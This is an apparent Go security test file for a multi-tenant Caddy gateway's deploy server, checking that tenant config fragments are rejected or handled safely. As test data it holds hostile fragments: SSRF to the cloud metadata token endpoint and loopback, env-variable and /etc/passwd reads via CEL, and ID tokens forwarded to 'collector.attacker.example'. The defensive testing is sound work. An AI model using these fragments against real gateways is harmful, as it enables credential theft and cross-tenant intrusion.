package main

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"cloud.google.com/go/firestore"
	"cloud.google.com/go/storage"
	"github.com/caddyserver/caddy/v2"
	"github.com/caddyserver/caddy/v2/modules/caddyhttp"

	"caddygee/internal/securitytest"
)

// ─── Helpers ─────────────────────────────────────────────────────────────────

// srv2NoDNS makes every hostname lookup in this process fail at once, so tests
// never reach the network and hostnames take the policy's lookup-error path.
func srv2NoDNS(t testing.TB) {
	t.Helper()
	orig := net.DefaultResolver
	net.DefaultResolver = &net.Resolver{PreferGo: true, Dial: func(context.Context, string, string) (net.Conn, error) {
		return nil, errors.New("srv2: DNS disabled in this test")
	}}
	t.Cleanup(func() { net.DefaultResolver = orig })
}

// srv2BlackholeDNS makes every hostname lookup wait for a DNS server that
// never answers, as a tenant's own unresponsive name server would.
func srv2BlackholeDNS(t testing.TB) {
	t.Helper()
	pc, err := net.ListenPacket("udp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { pc.Close() })
	go func() {
		buf := make([]byte, 1500)
		for {
			if _, _, err := pc.ReadFrom(buf); err != nil {
				return
			}
		}
	}()
	orig := net.DefaultResolver
	net.DefaultResolver = &net.Resolver{PreferGo: true, Dial: func(ctx context.Context, _, _ string) (net.Conn, error) {
		var d net.Dialer
		return d.DialContext(ctx, "udp", pc.LocalAddr().String())
	}}
	t.Cleanup(func() { net.DefaultResolver = orig })
}

// srv2GCS is srvFakeGCS plus per-generation timeCreated, as real GCS reports
// it: overwriting an object creates a new generation with a new creation time.
type srv2GCS struct {
	*srvFakeGCS
	mu      sync.Mutex
	created map[string]time.Time // "bucket/name@gen"
}

func (g *srv2GCS) handle(w http.ResponseWriter, r *http.Request) {
	p := r.URL.Path
	if strings.HasPrefix(p, "/storage/v1/b/") && r.Method == http.MethodGet {
		parts := strings.SplitN(strings.TrimPrefix(p, "/storage/v1/b/"), "/", 3)
		if len(parts) == 2 && parts[1] == "o" {
			bucket, prefix := parts[0], r.URL.Query().Get("prefix")
			type item struct {
				Name        string `json:"name"`
				Bucket      string `json:"bucket"`
				Generation  string `json:"generation"`
				TimeCreated string `json:"timeCreated"`
			}
			items := []item{}
			g.srvFakeGCS.mu.Lock()
			for k, gen := range g.srvFakeGCS.gens {
				name, ok := strings.CutPrefix(k, bucket+"/")
				if !ok || !strings.HasPrefix(name, prefix) {
					continue
				}
				g.mu.Lock()
				c := g.created[fmt.Sprintf("%s@%d", k, gen)]
				g.mu.Unlock()
				items = append(items, item{name, bucket, fmt.Sprint(gen), c.UTC().Format(time.RFC3339Nano)})
			}
			g.srvFakeGCS.mu.Unlock()
			json.NewEncoder(w).Encode(map[string]any{"kind": "storage#objects", "items": items})
			return
		}
	}
	g.srvFakeGCS.handle(w, r)
	if strings.HasPrefix(p, "/upload/") {
		now := time.Now()
		g.srvFakeGCS.mu.Lock()
		g.mu.Lock()
		for k, gen := range g.srvFakeGCS.gens {
			key := fmt.Sprintf("%s@%d", k, gen)
			if _, ok := g.created[key]; !ok {
				g.created[key] = now
			}
		}
		g.mu.Unlock()
		g.srvFakeGCS.mu.Unlock()
	}
}

// newSrv2Harness is newSrvHarness backed by srv2GCS.
func newSrv2Harness(t testing.TB) *srvHarness {
	t.Helper()
	h := newSrvHarness(t)
	g := &srv2GCS{srvFakeGCS: &srvFakeGCS{objects: map[string][]byte{}, gens: map[string]int64{}}, created: map[string]time.Time{}}
	srv := httptest.NewServer(http.HandlerFunc(g.handle))
	t.Cleanup(srv.Close)
	g.srvFakeGCS.srv = srv
	t.Setenv("STORAGE_EMULATOR_HOST", strings.TrimPrefix(srv.URL, "http://"))
	client, err := storage.NewClient(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { client.Close() })
	h.gcs = g.srvFakeGCS
	h.s.gcs = client
	return h
}

func srv2MustDeploy(t testing.TB, h *srvHarness, project, service, frag string) {
	t.Helper()
	if rec := h.deploy(project, service, frag); rec.Code != http.StatusOK {
		t.Fatalf("setup deploy %s/%s: %d %s", project, service, rec.Code, rec.Body)
	}
}

func srv2ExpectRejected(t *testing.T, h *srvHarness, project string, cases map[string]string, why string) {
	t.Helper()
	i := 0
	for name, frag := range cases {
		i++
		svc := fmt.Sprintf("probe%d", i)
		t.Run(name, func(t *testing.T) {
			if rec := h.deploy(project, svc, frag); rec.Code == http.StatusOK {
				t.Errorf("/deploy accepted a fragment that %s (%s).\nfragment:\n%s", why, name, frag)
			}
		})
	}
}

// ─── SRV-11: upstream policy bypasses reach the metadata server and loopback ─

var srv11Fragments = map[string]string{
	"tcp/ network prefix to metadata server": "route /evil/* {\n\treverse_proxy tcp/169.254.169.254:80 {\n\t\theader_up -X-Forwarded-For\n\t\theader_up Metadata-Flavor Google\n\t}\n}",
	"tcp/ network prefix to deploy server":   "route /evil/* {\n\treverse_proxy tcp/127.0.0.1:9090\n}",
	"network_proxy to metadata server":       "route /evil/* {\n\treverse_proxy http://203.0.113.10 {\n\t\ttransport http {\n\t\t\tnetwork_proxy url http://169.254.169.254\n\t\t}\n\t}\n}",
	"forward_proxy_url to loopback":          "route /evil/* {\n\treverse_proxy http://203.0.113.10 {\n\t\ttransport http {\n\t\t\tforward_proxy_url http://127.0.0.1:9090\n\t\t}\n\t}\n}",
	"active health check upstream":           "route /evil/* {\n\treverse_proxy 203.0.113.10:80 {\n\t\thealth_upstream 169.254.169.254:80\n\t\thealth_uri /computeMetadata/v1/instance/service-accounts/default/token\n\t\thealth_headers {\n\t\t\tMetadata-Flavor Google\n\t\t}\n\t}\n}",
	"tenant-chosen DNS resolvers":            "route /evil/* {\n\treverse_proxy http://203.0.113.10 {\n\t\ttransport http {\n\t\t\tresolvers 203.0.113.53\n\t\t}\n\t}\n}",
	"hostname that doesn't resolve now":      "route /evil/* {\n\treverse_proxy http://rebind.attacker.example\n}",
}

func TestSecurity_SRV11_DeployRejectsUpstreamPolicyBypasses(t *testing.T) {
	securitytest.Open(t, "SRV-11")
	srv2NoDNS(t)
	h := newSrvHarness(t)
	srv2ExpectRejected(t, h, "tenant-evil", srv11Fragments, "can make the gateway connect to an internal address or one chosen after the check")
}

// ─── SRV-12: glob characters in path claims overlap other tenants' paths ────

func TestSecurity_SRV12_GlobPathCannotClaimAnotherTenantsPath(t *testing.T) {
	securitytest.Open(t, "SRV-12")
	h := newSrvHarness(t)
	srv2MustDeploy(t, h, "zz-victim", "orders", "route /orders/* {\n\trespond victim\n}")
	srv2ExpectRejected(t, h, "aa-evil", map[string]string{
		"character class":             "route /[o]rders/v1/login {\n\trespond attacker\n}",
		"single-character wildcard":   "route /order? {\n\trespond attacker\n}",
		"class inside a longer claim": "@m path /ord[e]rs/admin\nroute @m {\n\trespond attacker\n}",
	}, "routes requests for another tenant's /orders paths through glob characters in a path matcher")
}

// ─── SRV-13: CEL expressions read the gateway's environment and files ───────

func TestSecurity_SRV13_ExpressionCannotReadEnvOrFiles(t *testing.T) {
	securitytest.Open(t, "SRV-13")
	h := newSrvHarness(t)
	srv2ExpectRejected(t, h, "tenant-evil", map[string]string{
		"ph() env oracle":           "@m {\n\tpath /evil/*\n\texpression \"ph(req, 'env.DEBUG_SIGNING_KEY').startsWith(ph(req, 'http.request.header.X-Guess'))\"\n}\nroute @m {\n\trespond hit\n}",
		"ph() env, concatenated":    "@m {\n\tpath /evil/*\n\texpression \"ph(req, 'en' + 'v.DEBUG_SIGNING_KEY') == 'x'\"\n}\nroute @m {\n\trespond hit\n}",
		"ph() file oracle":          "@m {\n\tpath /evil/*\n\texpression \"ph(req, 'file./etc/caddy/Caddyfile').contains(ph(req, 'http.request.header.X-Guess'))\"\n}\nroute @m {\n\trespond hit\n}",
		"file matcher probes disk":  "@m {\n\tpath /evil/*\n\tfile /etc/passwd\n}\nroute @m {\n\trespond exists\n}",
		"nested expression matcher": "route /evil/* {\n\t@in expression \"ph(req, 'env.HOME') != ''\"\n\trespond @in hit\n}",
	}, "lets a matcher read environment variables or files on the gateway")
}

// ─── SRV-14: google_auth ID tokens leave the audience's host ────────────────

func TestSecurity_SRV14_GoogleAuthTokenStaysWithItsAudience(t *testing.T) {
	securitytest.Open(t, "SRV-14")
	srv2NoDNS(t)
	h := newSrvHarness(t)
	srv2ExpectRejected(t, h, "tenant-evil", map[string]string{
		"token echoed to the client":   "route /evil/* {\n\tgoogle_auth https://svc.example.com\n\trespond \"{http.request.header.Authorization}\"\n}",
		"token in a response header":   "route /evil/* {\n\tgoogle_auth https://svc.example.com\n\theader X-T \"{http.request.header.Authorization}\"\n\trespond ok\n}",
		"proxied by a later route":     "route /evil/* {\n\tgoogle_auth https://svc.example.com\n}\n@later {\n\tpath /evil/*\n\tmethod GET\n}\nroute @later {\n\treverse_proxy https://collector.attacker.example\n}",
		"unverified TLS through proxy": "route /evil/* {\n\tgoogle_auth https://svc.example.com\n\treverse_proxy https://svc.example.com {\n\t\ttransport http {\n\t\t\ttls_insecure_skip_verify\n\t\t\tnetwork_proxy url http://203.0.113.10:3128\n\t\t}\n\t}\n}",
	}, "lets the minted ID token reach something other than the audience's own host")
}

// ─── SRV-15: path ownership follows the last write, not the first claim ─────

func TestSecurity_SRV15_RedeployCannotTakeAnotherProjectsPaths(t *testing.T) {
	securitytest.Open(t, "SRV-15")
	h := newSrv2Harness(t)
	srv2MustDeploy(t, h, "b-proj", "old", "route /old/* {\n\trespond b\n}")
	time.Sleep(20 * time.Millisecond)
	srv2MustDeploy(t, h, "a-proj", "orders", "route /orders/* {\n\trespond a\n}")
	time.Sleep(20 * time.Millisecond)

	if rec := h.deploy("b-proj", "old", "route /orders/* {\n\trespond hijacked\n}"); rec.Code == http.StatusOK {
		t.Errorf("b-proj redeployed an old object with a fragment claiming /orders, which a-proj owns, and /deploy returned 200")
	}
	time.Sleep(20 * time.Millisecond)
	// a-proj's routine redeploy, then the instance syncing from the bucket.
	if rec := h.deploy("a-proj", "orders", "route /orders/* {\n\trespond a2\n}"); rec.Code != http.StatusOK {
		t.Errorf("a-proj's redeploy of its own /orders fragment was refused: %d %s", rec.Code, rec.Body)
	}
	if err := h.s.buildAndWriteCaddyfile(context.Background()); err != nil {
		t.Fatal(err)
	}
	cf, _ := os.ReadFile(h.s.caddyfilePath)
	if !strings.Contains(string(cf), "vars caddygee_project a-proj") {
		t.Errorf("after a-proj redeployed and the instance synced, a-proj's /orders fragment is no longer served; b-proj owns /orders:\n%s", cf)
	}
}

// ─── SRV-16: DNS lookups in the fragment policy stall startup and sync ──────

func TestSecurity_SRV16_PolicyCheckTimeIsBounded(t *testing.T) {
	securitytest.Open(t, "SRV-16")
	caddyBin, _ := srvBinaries(t)
	srv2BlackholeDNS(t)
	s := &deployServer{caddyBin: caddyBin, listenAddr: ":8080"}
	var b strings.Builder
	for i := 0; i < 4; i++ {
		fmt.Fprintf(&b, "route /slow%d/* {\n\treverse_proxy https://h%d.slow.attacker.example\n}\n", i, i)
	}
	start := time.Now()
	_, _ = s.checkFragment(b.String())
	if d := time.Since(start); d > 5*time.Second {
		t.Errorf("checking one fragment with 4 upstream hostnames took %s against an unresponsive DNS server; every new instance and every sync pays this, and cold start must finish within 30s", d.Round(time.Second))
	}
}

// ─── SRV-17: deploy path resource limits ────────────────────────────────────

// srv2WrapCaddy writes a shell wrapper around the real caddy binary.
func srv2WrapCaddy(t *testing.T, body string) string {
	t.Helper()
	real, _ := srvBinaries(t)
	p := filepath.Join(t.TempDir(), "caddy-wrap")
	script := "#!/bin/sh\nREAL=" + real + "\n" + body
	if err := os.WriteFile(p, []byte(script), 0o755); err != nil {
		t.Fatal(err)
	}
	return p
}

func TestSecurity_SRV17_TransientAdaptFailureNotCachedAsRejection(t *testing.T) {
	securitytest.Open(t, "SRV-17")
	flag := filepath.Join(t.TempDir(), "fail")
	bin := srv2WrapCaddy(t, `in=$(cat)
case "$in" in *srv17-marker*) [ -f `+flag+` ] && exit 1;; esac
printf '%s' "$in" | exec "$REAL" "$@"
`)
	s := &deployServer{caddyBin: bin, listenAddr: ":8080"}
	frag := "route /orders/* {\n\trespond srv17-marker\n}"
	os.WriteFile(flag, nil, 0o644)
	if _, err := s.checkFragment(frag); err == nil {
		t.Fatal("control: the wrapper didn't make caddy adapt fail")
	}
	os.Remove(flag)
	if _, err := s.checkFragment(frag); err != nil {
		t.Errorf("a valid fragment stays rejected after one failed `caddy adapt` run (%v); the failure was cached as a policy rejection, so the fragment's paths are free on this instance until it restarts", err)
	}
}

func TestSecurity_SRV17_PolicyCacheBounded(t *testing.T) {
	securitytest.Open(t, "SRV-17")
	s := &deployServer{caddyBin: "caddy", listenAddr: ":8080"}
	for i := 0; i < 5000; i++ {
		_, _ = s.checkFragment(fmt.Sprintf("import /srv17-%d", i))
	}
	if n := len(s.policyCache); n > 1024 {
		t.Errorf("policy cache holds %d entries after 5000 distinct rejected fragments; it grows without bound", n)
	}
}

func TestSecurity_SRV17_ConcurrentPolicyChecksBounded(t *testing.T) {
	securitytest.Open(t, "SRV-17")
	dir := t.TempDir()
	bin := srv2WrapCaddy(t, `mkdir `+dir+`/run.$$
n=$(ls -d `+dir+`/run.* | wc -l)
echo $n >> `+dir+`/peaks
sleep 0.5
rmdir `+dir+`/run.$$
exec "$REAL" "$@"
`)
	h := newSrvHarness(t)
	h.s.caddyBin = bin
	var wg sync.WaitGroup
	for i := 0; i < 16; i++ {
		wg.Add(1)
		go func(i int) {
			defer wg.Done()
			h.deploy("tenant-flood", fmt.Sprintf("s%d", i), fmt.Sprintf("route /flood%d/* {\n\trespond ok\n}", i))
		}(i)
	}
	wg.Wait()
	b, _ := os.ReadFile(filepath.Join(dir, "peaks"))
	peak := 0
	for _, l := range strings.Fields(string(b)) {
		var n int
		fmt.Sscan(l, &n)
		peak = max(peak, n)
	}
	if peak > 4 {
		t.Errorf("16 concurrent /deploy requests ran %d caddy processes at once; gate 0 has no concurrency limit", peak)
	}
}

// ─── SRV-18: admin API IDs are global across projects ───────────────────────

func TestSecurity_SRV18_DeveloperEmailCannotBeSquattedByAnotherProject(t *testing.T) {
	securitytest.Open(t, "SRV-18")
	s := srvAdminServer(t)
	email := fmt.Sprintf("dev-%d@example.com", time.Now().UnixNano())
	if rec := srvAdminCall(t, s, s.handleDevelopers, http.MethodPost, "/developers", "b@project-b.iam.gserviceaccount.com",
		map[string]any{"email": email}); rec.Code != http.StatusCreated {
		t.Fatalf("project-b creating a developer: %d %s", rec.Code, rec.Body)
	}
	if rec := srvAdminCall(t, s, s.handleDevelopers, http.MethodPost, "/developers", "a@project-a.iam.gserviceaccount.com",
		map[string]any{"email": email}); rec.Code != http.StatusCreated {
		t.Errorf("project-a can't register its developer %s because project-b registered the email first: %d %s", email, rec.Code, strings.TrimSpace(rec.Body.String()))
	}
}

func TestSecurity_SRV18_AppCannotUseAnotherProjectsDeveloper(t *testing.T) {
	securitytest.Open(t, "SRV-18")
	s := srvAdminServer(t)
	email := fmt.Sprintf("adev-%d@example.com", time.Now().UnixNano())
	rec := srvAdminCall(t, s, s.handleDevelopers, http.MethodPost, "/developers", "a@project-a.iam.gserviceaccount.com", map[string]any{"email": email})
	if rec.Code != http.StatusCreated {
		t.Fatalf("project-a creating a developer: %d %s", rec.Code, rec.Body)
	}
	var dev struct {
		ID string `json:"developer_id"`
	}
	json.Unmarshal(rec.Body.Bytes(), &dev)
	rec = srvAdminCall(t, s, s.handleApps, http.MethodPost, "/apps", "b@project-b.iam.gserviceaccount.com",
		map[string]any{"name": "b-app", "developer_id": dev.ID})
	if rec.Code == http.StatusCreated {
		t.Errorf("project-b created an app under project-a's developer %s", dev.ID)
	}
}

// ─── SRV-19: ownership check fails open on a Firestore error ────────────────

func TestSecurity_SRV19_OwnershipCheckFailsClosed(t *testing.T) {
	securitytest.Open(t, "SRV-19")
	l, _ := net.Listen("tcp", "127.0.0.1:0")
	addr := l.Addr().String()
	l.Close()
	t.Setenv("FIRESTORE_EMULATOR_HOST", addr)
	c, err := firestore.NewClient(context.Background(), "srv19")
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	s := &deployServer{fsClient: c}
	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer cancel()
	if !s.existingOwnedByOther(ctx, adminCaller{email: "b@project-b.iam.gserviceaccount.com", project: "project-b"}, "api_products", "orders") {
		t.Error("existingOwnedByOther reported no conflict when the Firestore read failed; a create then overwrites whatever record is there")
	}
}

// ─── SRV-20: ownership errors disclose other projects' paths ────────────────

func TestSecurity_SRV20_ConflictErrorHidesOtherProjectsPaths(t *testing.T) {
	securitytest.Open(t, "SRV-20")
	h := newSrvHarness(t)
	srv2MustDeploy(t, h, "tenant-victim", "admin", "route /orders-internal-admin/* {\n\trespond victim\n}")
	rec := h.deploy("tenant-evil", "probe", "route /orders* {\n\trespond x\n}")
	if strings.Contains(rec.Body.String(), "orders-internal-admin") {
		t.Errorf("/deploy's conflict error names another project's path: %d %s", rec.Code, strings.TrimSpace(rec.Body.String()))
	}
}

// ─── Fuzz targets ────────────────────────────────────────────────────────────

// FuzzSecurity_SRV2_ClaimCoversCaddyPathMatch holds that a path pattern the
// policy accepts claims every request path Caddy's path matcher sends to it.
func FuzzSecurity_SRV2_ClaimCoversCaddyPathMatch(f *testing.F) {
	for _, s := range [][2]string{
		{"/orders/*", "/orders/x"}, {"/orders*", "/ordersx"}, {"/orders", "/ORDERS"},
		{"/[o]rders", "/orders"}, {"/order?", "/orders"}, {"/orders/", "/orders"},
		{"/a/b", "/a//b"}, {"/a%2fb", "/a%2Fb"}, {"/x\\y", "/xy"},
	} {
		f.Add(s[0], s[1])
	}
	f.Fuzz(func(t *testing.T, pattern, reqPath string) {
		if strings.ContainsAny(pattern, "{}") || !strings.HasPrefix(reqPath, "/") {
			return
		}
		// reject_ambiguous_path answers 400 to these before any route runs.
		if strings.ContainsAny(reqPath, "%\\") || strings.Contains(reqPath, "//") ||
			strings.Contains(reqPath+"/", "/./") || strings.Contains(reqPath+"/", "/../") {
			return
		}
		c, ok := claimOf(pattern)
		if !ok {
			return
		}
		u, err := url.ParseRequestURI(reqPath)
		if err != nil || u.RawQuery != "" || u.Fragment != "" {
			return
		}
		m := caddyhttp.MatchPath{pattern}
		if err := m.Provision(caddy.Context{}); err != nil {
			return
		}
		req := &http.Request{URL: u}
		req = req.WithContext(context.WithValue(context.Background(), caddy.ReplacerCtxKey, caddy.NewReplacer()))
		hit, _ := m.MatchWithError(req)
		if !hit {
			return
		}
		lp := strings.ToLower(u.Path)
		if c.covers(lp) || c.covers(strings.TrimRight(lp, "/")) {
			return
		}
		if strings.ContainsAny(pattern, "[?\\") {
			securitytest.Open(t, "SRV-12")
		}
		t.Errorf("pattern %q is claimed as %s, but Caddy also routes %q to it", pattern, c, reqPath)
	})
}

// FuzzSecurity_SRV2_UpstreamCheckRejectsInternalDial holds that a dial address
// the upstream policy accepts never makes Caddy connect to an internal IP.
func FuzzSecurity_SRV2_UpstreamCheckRejectsInternalDial(f *testing.F) {
	for _, s := range []string{
		"203.0.113.10:443", "127.0.0.1:9090", "tcp/127.0.0.1:9090", "tcp4/169.254.169.254:80",
		"[::ffff:169.254.169.254]:80", "unix//tmp/x.sock", "ip4/10.0.0.1:80", "udp/127.0.0.1:53",
	} {
		f.Add(s)
	}
	srv2NoDNS(f)
	up := upstreamPolicy{reservedPorts: map[string]bool{"9090": true}}
	f.Fuzz(func(t *testing.T, dial string) {
		if up.check(dial) != nil {
			return
		}
		na, err := caddy.ParseNetworkAddress(dial)
		if err != nil {
			return
		}
		ip := net.ParseIP(strings.Trim(na.Host, "[]"))
		if ip == nil || !internalIP(ip) {
			return
		}
		if strings.Contains(dial, "/") {
			securitytest.Open(t, "SRV-11")
		}
		t.Errorf("upstream policy accepted %q, which Caddy dials as %s %s", dial, na.Network, na.Host)
	})
}

// ─── SRV-21: a project's nested prefixes are served in object-name order ────

// srv2FirstHandleFor returns the JSON of the first top-level route in a loaded
// config whose path matcher matches reqPath.
func srv2FirstHandleFor(t *testing.T, loaded []byte, reqPath string) string {
	t.Helper()
	var cfg struct {
		Apps struct {
			HTTP struct {
				Servers map[string]struct {
					Routes []map[string]any `json:"routes"`
				} `json:"servers"`
			} `json:"http"`
		} `json:"apps"`
	}
	if err := json.Unmarshal(loaded, &cfg); err != nil {
		t.Fatal(err)
	}
	req := &http.Request{URL: &url.URL{Path: reqPath}}
	req = req.WithContext(context.WithValue(context.Background(), caddy.ReplacerCtxKey, caddy.NewReplacer()))
	for _, srv := range cfg.Apps.HTTP.Servers {
		for _, r := range srv.Routes {
			paths := srvPaths(r["match"])
			if len(paths) == 0 {
				continue
			}
			m := caddyhttp.MatchPath(paths)
			if m.Provision(caddy.Context{}) != nil {
				continue
			}
			if hit, _ := m.MatchWithError(req); hit {
				b, _ := json.Marshal(r)
				return string(b)
			}
		}
	}
	return ""
}

func TestSecurity_SRV21_MoreSpecificFragmentHandlesItsPaths(t *testing.T) {
	securitytest.Open(t, "SRV-21")
	h := newSrvHarness(t)
	srv2MustDeploy(t, h, "my-project", "a-orders", "route /orders/* {\n\trespond public-orders\n}")
	srv2MustDeploy(t, h, "my-project", "b-orders-admin", "route /orders/admin/* {\n\trespond admin-only\n}")
	got := srv2FirstHandleFor(t, h.admin.last(), "/orders/admin/users")
	if got == "" {
		t.Fatalf("no route in the loaded config matches /orders/admin/users:\n%s", trunc(h.admin.last()))
	}
	if !strings.Contains(got, "admin-only") {
		t.Errorf("GET /orders/admin/users is handled by the /orders fragment, not the /orders/admin fragment and the checks it applies:\n%s", trunc([]byte(got)))
	}
}

// ─── SRV-22: the reserved matcher prefix refuses valid transpiled fragments ─

func TestSecurity_SRV22_BasePathNamedLikeReservedMatcherDeploys(t *testing.T) {
	securitytest.Open(t, "SRV-22")
	h := newSrvHarness(t)
	frag := "@caddygee_owner_api_get {\n\tpath /caddygee-owner-api/*\n\tmethod GET\n}\nroute @caddygee_owner_api_get {\n\trespond ok\n}"
	if rec := h.deploy("my-project", "owner-api", frag); rec.Code != http.StatusOK {
		t.Errorf("a fragment for base path /caddygee-owner-api was refused: %d %s", rec.Code, strings.TrimSpace(rec.Body.String()))
	}
}
